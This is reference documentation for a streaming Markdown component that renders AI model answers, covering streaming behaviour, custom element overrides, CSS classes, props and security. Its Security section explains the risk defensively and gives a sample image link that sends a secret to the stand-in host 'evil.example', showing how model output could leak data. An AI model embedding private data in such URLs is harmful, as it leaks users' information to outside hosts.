---
title: Markdown
description: "Safe Markdown for model answers, rendered as real elements and updated block by block while it streams."
template: reference
status: experimental
related: [components/code-block, components/chat-message, components/streaming-text]
---

`Markdown` renders CommonMark plus the GFM parts chat answers use (tables, task lists, strikethrough, autolinks) with the Rivet UI typography. `@rivetjs/cdk/markdown` parses the text into plain data and the component builds elements from it: raw HTML stays text and links are limited to http(s), mailto, tel and relative URLs, so model output can never inject markup.

## Usage

```tsx
import { Markdown } from "@rivetjs/ui/markdown";
```

::example{id=markdown-basic}

## Anatomy

```tsx
<Markdown content={() => text()} isStreaming={() => streaming()} />
```

Fill the signal from a `fetch` body with `streamText(signal, response.body)` from `@rivetjs/cdk/chat`: one signal write per chunk.

Additional exported parts: `Markdown.Root`.

## Examples

### Streaming

Pass accessors as `content` and `isStreaming`. A frame queue reveals incoming chunks character by character, independently of network chunk boundaries. Live text is rendered by the same character component and stylesheet as [StreamingText](/components/streaming-text/): identical keyframes, timing and easing, with no extra paragraph fade. Existing text stays in place and paragraphs, list items and code follow the document flow. Emoji and combining marks stay together. The default rate is 80 visible characters per second, accelerating for large bursts to catch up within 240ms; `streamingSpeed={0}` displays chunks immediately.

Finished blocks keep their DOM nodes. While streaming, open marks in the last block (`**`, `__`, `~~`, a backtick) are closed for display and a line stands behind the last letter, in the middle of its height, and stays with the letters. The root uses its natural height: arriving letters are immediately in view, with no clipped container or accordion-style height animation. Pending letters finish revealing after `isStreaming` becomes false, then the line goes away. Character nodes remain in place so their final fade finishes without snapping to full opacity. An open code fence streams as plain characters and is highlighted once it closes. Fenced code renders as a [CodeBlock](/components/code-block/). Reduced motion displays input immediately, with no fades and no blinking.

::example{id=markdown-streaming}

### Custom components

`components` replaces the element rendered for a node type. Keys are HTML tag names: `h1`–`h6`, `p`, `blockquote`, `ul`, `ol`, `li`, `hr`, `a`, `img`, `strong`, `em`, `del`, `code` (inline code), `pre` (a fenced block, replacing the whole [CodeBlock](/components/code-block/)), `table`, `th`, `td`, `br` and `input` (the task-list checkbox). Each override is a function of `{ class, children, …attributes }` that returns the element: `class` is the default Markdown class, `children` is already rendered (and live while streaming: finished blocks keep their nodes, the block being written keeps its characters), and nodes carry their own attributes (`href`, `src`, `alt`, `level`, `start`, `code` / `language` / `closed` for `pre`). Elements are still built from the parsed AST, never from HTML, so an override cannot receive unsafe URLs or raw markup. Tight list-item paragraphs have no `<p>`, so `p` is not called for them. The map is read once when the Markdown is created.

::example{id=markdown-custom-components}

## Customization

### Tailwind CSS

::example{id=markdown-custom-styles}

### Global CSS

```css
@layer components {
  .markdown__blockquote {
    border-color: var(--accent);
  }
  .markdown__link {
    text-underline-offset: 3px;
  }
}
```

To change an element itself, use `components`, see [Custom components](#custom-components).

## Styling Reference

### CSS Classes

| Class                                                        | Applied                                        |
| ------------------------------------------------------------ | ---------------------------------------------- |
| `markdown`                                                   | root                                           |
| `markdown__code-block[data-streaming]`                       | a fence still open while streaming             |
| `markdown__heading` / `--1` … `--6`                          | headings                                       |
| `markdown__paragraph`                                        | paragraphs                                     |
| `markdown__list` / `--ordered` / `markdown__list-item`       | lists                                          |
| `markdown__task-checkbox`                                    | task list box                                  |
| `markdown__blockquote`                                       | quotes                                         |
| `markdown__table-wrapper` / `markdown__table`                | tables (scrolling wrapper)                     |
| `markdown__code-block`                                       | fenced code (a `code-block`)                   |
| `markdown__inline-code`                                      | inline code                                    |
| `markdown__strong` / `__del` / `__link` / `__image` / `__hr` | inline marks, links, images, rules             |
| `markdown__caret`                                            | the line behind the last letter (also `streaming-text__caret`) |
| `markdown__tail`                                             | streaming blocks wrapper (`display: contents`) |
| `markdown__live`                                             | a block entering while streaming               |
| `markdown__character`                                        | a streamed visible character (also `streaming-text__character`; shared fade)        |

## API Reference

See the [full module API](/api/rivetjs/ui/markdown/) for every named export and part prop type.

| Prop             | Type                       | Default |
| ---------------- | -------------------------- | ------- |
| `content`        | `string \| () => string`   | —       |
| `children`       | `string`                   | —       |
| `isStreaming`    | `boolean \| () => boolean` | `false` |
| `streamingSpeed` | `number`                   | `80`    |
| `showCaret`      | `boolean`                  | `true`  |
| `components`     | `MarkdownComponents`       | —       |
| `class`          | `string`                   | —       |

Other `div` attributes pass to the root. Not supported: reference links, footnotes, raw HTML blocks.

::api{symbol="@rivetjs/ui/markdown#MarkdownProps"}

## Security

`Markdown` drops raw HTML and unsafe URLs, and images send no referrer. Images on other hosts do not load by default: their alt text renders instead, because `![x](https://evil.example/log?d=<secret>)` in model output would send whatever the model put in that URL to that host, without a click. The check applies to the URL the browser would fetch, so `/\\host` or a leading space does not get past it. Relative images load as usual.

Pass `remoteImages` when the source is trusted. If it renders model output that can see data the reader should not leak, such as other documents or tool results, also limit the hosts with a Content Security Policy. Rivet's default policy covers scripts only and sets no `img-src`.

```ts
start({
  csp: {
    directives: {
      "img-src": ["'self'", "data:", "https://images.example.com"],
    },
  },
});
```

`createApp({ csp: { directives } })` takes the same option. Keep `data:` if the page uses `Picture` placeholders. To decide per image instead, set `remoteImages` and override `img` in `components`. See the [CSP guide](https://rivetjs.severyn.pro/guides/security/csp/).

## Accessibility

headings, lists, tables and quotes are their native elements; images keep their alt text and send no referrer (`referrerpolicy="no-referrer"`: an image URL in model output cannot learn the page address); task-list checkboxes are read-only.

## Related Components

- [StreamingText](/components/streaming-text/): the same letters for plain text.
- [CodeBlock](/components/code-block/): the code in an answer.
- [ChatMessage](/components/chat-message/): the message around it.
- [ChatSource](/components/chat-source/): where a sentence comes from.
